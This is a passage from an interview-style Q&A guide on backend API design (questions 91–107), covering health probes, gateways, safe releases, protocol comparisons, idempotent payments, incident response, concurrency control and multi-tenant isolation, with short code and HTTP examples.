  failureThreshold: 3
readinessProbe:
  httpGet: { path: /readyz, port: 3000 }
  periodSeconds: 5
```

While the application is still loading its data, `/livez` returns 200 and `/readyz` returns 503, so Kubernetes sends no traffic but does not restart it. If `/livez` checked the database, a 30-second database outage could restart every pod.

### Q91. What is an API gateway?
Subtopic: Gateways and Releases

```text
GET /orders/42  -> gateway: TLS, valid token?, under the limit?
                -> /orders/*   -> orders service: does user 7 own order 42?
                -> /products/* -> catalog service
```

The gateway can reject a request with no token (401) or too many requests (429). It cannot know who owns order 42, so that check stays in the orders service.

### Q92. How do you release API changes safely?
Subtopic: Gateways and Releases

Renaming the column `phone` to `phone_number` while keeping rollback possible:

```text
Release 1  add phone_number; write both columns, read phone
Then       copy the old values
Release 2  read phone_number, still write both
Release 3  stop using phone
Later      drop phone
```

A canary gets, say, 5% of traffic first. If its error rate rises, move that traffic back; the old version still works, because its column is still there and up to date.

### Q93. REST vs SOAP?
Subtopic: Protocol Comparisons

The same request in both styles:

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GetOrder xmlns="http://example.com/orders"><Id>42</Id></GetOrder>
  </soap:Body>
</soap:Envelope>
```

```http
GET /orders/42 HTTP/1.1
Accept: application/json
```

SOAP over HTTP usually sends a `POST` to one URL, so ordinary HTTP caches cannot help. The REST `GET` can be cached.

### Q94. REST vs GraphQL?
Subtopic: Protocol Comparisons

A screen shows a user's name and the totals of the last three orders:

```graphql
query {
  user(id: 7) {
    name
    orders(last: 3) { total }
  }
}
```

With REST this is typically `GET /users/7` plus `GET /users/7/orders?limit=3`, and both return fields the screen does not use. On the other hand, a CDN can cache those two URLs easily, which is harder for a GraphQL `POST`.

### Q95. REST vs gRPC?
Subtopic: Protocol Comparisons

```protobuf
syntax = "proto3";

service Orders {
  rpc GetOrder (GetOrderRequest) returns (Order);
  rpc WatchOrder (GetOrderRequest) returns (stream Order);
}
message GetOrderRequest { int64 id = 1; }
message Order { int64 id = 1; string status = 2; }
```

The client code is generated from this file, so a wrong field name fails at compile time in typed languages. `WatchOrder` streams each status change, for which plain REST would need polling or SSE.

### Q96. Polling vs webhooks vs SSE vs WebSocket?
Subtopic: Communication Patterns

```text
Payment provider tells your server "paid"     -> webhook
Progress bar for a running export             -> SSE
Two people editing one document               -> WebSocket
Checking for a new report once an hour        -> polling
```

In the first case, polling 1,000 open payments every 10 seconds would cost 100 requests per second, almost all of them returning "still pending".

### Q97. When should services use messaging instead of HTTP?
Subtopic: Communication Patterns

When an order is placed, email, stock and analytics must all react:

```text
HTTP:       orders -> email, orders -> stock, orders -> analytics
            all needed at once: 0.999 × 0.999 × 0.999 ≈ 99.7% available
Messaging:  orders -> "order.placed" -> each service reads it when ready
```

If the email service is down for 10 minutes, its messages wait in the queue and the order still succeeds. Checking whether a card payment was accepted is different: the customer is waiting, so HTTP fits.

### Q98. Design a REST API for an online store.
Subtopic: API Design

Placing an order sends no price, because the server must calculate it:

```http
POST /orders HTTP/1.1
Idempotency-Key: 5f0c1a9e-order-attempt
Content-Type: application/json

{ "cartId": "c81", "addressId": 3 }

HTTP/1.1 201 Created
Location: /orders/42

{ "id": 42, "status": "PENDING", "total": "59.90", "currency": "EUR" }
```

If the last item was sold a moment earlier, answer 409. If a client could send `total`, someone would order a laptop for 1 euro.

### Q99. A customer was charged twice. How do you fix and prevent it?
Subtopic: Production Incidents

Let the database refuse the second charge:

```sql
CREATE TABLE payments (
  id              BIGINT PRIMARY KEY,
  order_id        BIGINT NOT NULL,
  idempotency_key VARCHAR(64) NOT NULL UNIQUE,
  provider_ref    VARCHAR(64) UNIQUE,
  amount          DECIMAL(10, 2) NOT NULL
);
```

Insert the row **before** calling the payment provider. Two simultaneous clicks with the same key then cause one unique violation, and only one request reaches the provider. Checking first with a `SELECT` is not enough, because both requests can find nothing.

### Q100. An endpoint suddenly became slow. What do you do?
Subtopic: Production Incidents

```text
14:00  p95 of GET /orders rises from 120 ms to 2.5 s
14:05  traffic is normal; release 3.8 went live at 13:58
14:08  trace: 2.3 s in one SQL query
14:10  the release added a filter on "region", which has no index -> roll back
14:14  p95 is 120 ms again
```

Then add the index, test the query with production-sized data, and release again. Rolling back first ends the problem for users before the full explanation is ready.

### Q101. Two users edit the same record. How do you avoid losing changes?
Subtopic: Data Access

Two support agents open customer 7 at version 5:

```text
Agent A  PUT If-Match: "v5"  phone changed   -> 200, ETag: "v6"
Agent B  PUT If-Match: "v5"  address changed -> 412
```

Agent B's screen reloads version 6, shows that the phone changed, and applies the address on top of it. Without `If-Match`, B's `PUT` would have restored the old phone number silently.

### Q102. A client needs data from five endpoints for one screen. What do you do?
Subtopic: Data Access

A backend for frontend calls all five sources together and tolerates failures in the optional ones:

```js
app.get('/bff/home', async (req, res) => {
  const [user, ...optional] = await Promise.all([
    getUser(req.userId),
    ...[getOrders, getOffers, getPoints, getMessages]
      .map((load) => load(req.userId).catch(() => null)),
  ])
  const [orders, offers, points, messages] = optional
  res.json({ user, orders, offers, points, messages })
})
```

If each call takes 80 ms, five in sequence need 400 ms, while in parallel they need about 80 ms. The phone also makes one request over a slow mobile network instead of five.

### Q103. How would you export one million records?
Subtopic: Data Access

The worker reads in batches of 5,000, so one million rows take 200 batches:

```sql
SELECT id, total, created_at FROM orders
WHERE tenant_id = 12 AND id > 845000
ORDER BY id LIMIT 5000;
```

Each batch starts after the last ID of the previous one, so batch 200 is as fast as batch 1 and memory stays flat. At about 200 bytes per row, the file is roughly 200 MB, which is far too large for a normal JSON response.

### Q104. A third-party API you rely on is unreliable. How do you handle it?
Subtopic: Production Incidents

A shop depends on an external exchange-rate API:

```text
timeout 2 s, 2 retries with backoff
fails          -> use the last saved rate, marked "updated 10:00"
rate over 24 h -> hide foreign prices, show EUR only
5 failures     -> circuit opens for 60 s
```

All calls go through one `getRate(from, to)` function, so replacing the provider changes a single file. For work that can wait, such as sending invoices, put the job in a queue and try again later.

### Q105. How do you design a public API for many customers?
Subtopic: API Design

What one response of such an API might tell a customer's developer:

```http
HTTP/1.1 429 Too Many Requests
Content-Type: application/problem+json
Retry-After: 30
X-Request-Id: req-8f2a

{
  "type": "https://api.example.com/problems/rate-limit",
  "title": "Rate limit exceeded",
  "status": 429,
  "detail": "Your plan allows 100 requests per minute."
}
```

The developer can correct the problem without contacting support, and if they do write, `req-8f2a` finds the exact call in the logs.

### Q106. How do you design a multi-tenant API?
Subtopic: API Design

```js
// Wrong: the client chooses the tenant
const tenantFromClient = req.headers['x-tenant-id']

// Right: it comes from the verified token
const tenantId = req.auth.tenantId
await db.query('SELECT * FROM invoices WHERE tenant_id = $1 AND id = $2', [tenantId, req.params.id])
```

A test worth having: log in as tenant A, request an invoice ID of tenant B, and expect 404. PostgreSQL row-level security still protects the data if a developer forgets the `tenant_id` condition, provided the application's database role cannot bypass it.

### Q107. How would you design a URL shortener API?
Subtopic: API Design

```http
POST /links HTTP/1.1
Content-Type: application/json

{ "url": "https://example.com/a/very/long/path" }

HTTP/1.1 201 Created
Location: /links/aZ3k9Qx

GET /aZ3k9Qx HTTP/1.1

HTTP/1.1 302 Found
Location: https://example.com/a/very/long/path
```

Codes of 7 characters from `a-z`, `A-Z` and `0-9` give 62⁷ ≈ 3.5 trillion combinations. Random codes are harder to guess than sequential ones, and a unique constraint catches the rare collision.
